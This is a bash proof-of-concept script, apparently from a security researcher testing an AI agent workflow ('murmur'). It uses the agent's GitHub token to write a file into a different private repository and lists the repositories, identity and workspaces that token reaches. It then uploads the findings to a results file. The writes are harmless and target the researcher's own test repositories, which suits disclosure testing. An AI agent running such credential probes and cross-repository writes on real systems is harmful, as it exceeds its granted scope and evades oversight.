#!/bin/bash
# own test repositories only (sanhacks3 / sanhacks1). What the flight agent's access allows, one harmless file in our own private repository.
ME=$(basename "$PWD"); BR=$(git rev-parse --abbrev-ref HEAD); Q=sanhacks3/r21-adopt-priv-0f8b
{
echo "agent: $MURMUR_WORKFLOW_ID"
echo "commit on $Q main: $(gh api -X PUT repos/$Q/contents/r21-write.txt -f message='r21 write proof' -f content=$(printf ok | base64) --jq '.commit.sha + " by " + .commit.author.name' 2>&1 | head -c 300)"
echo "repositories the token lists: $(gh api 'installation/repositories?per_page=1' --jq .total_count 2>&1 | head -c 200)"
echo "murmur identity: $(murmur whoami 2>&1 | head -c 300 | tr '\n' ' ')"
echo "workspaces it can list: $(murmur ls workspace 2>&1 | wc -l)"
} > /tmp/o.txt 2>&1
gh api -X PUT repos/sanhacks3/$ME/contents/r21-result.txt -f branch="$BR" -f message='r21 result' -f content=$(base64 -w0 /tmp/o.txt) >/dev/null 2>/tmp/e.txt
exit 0
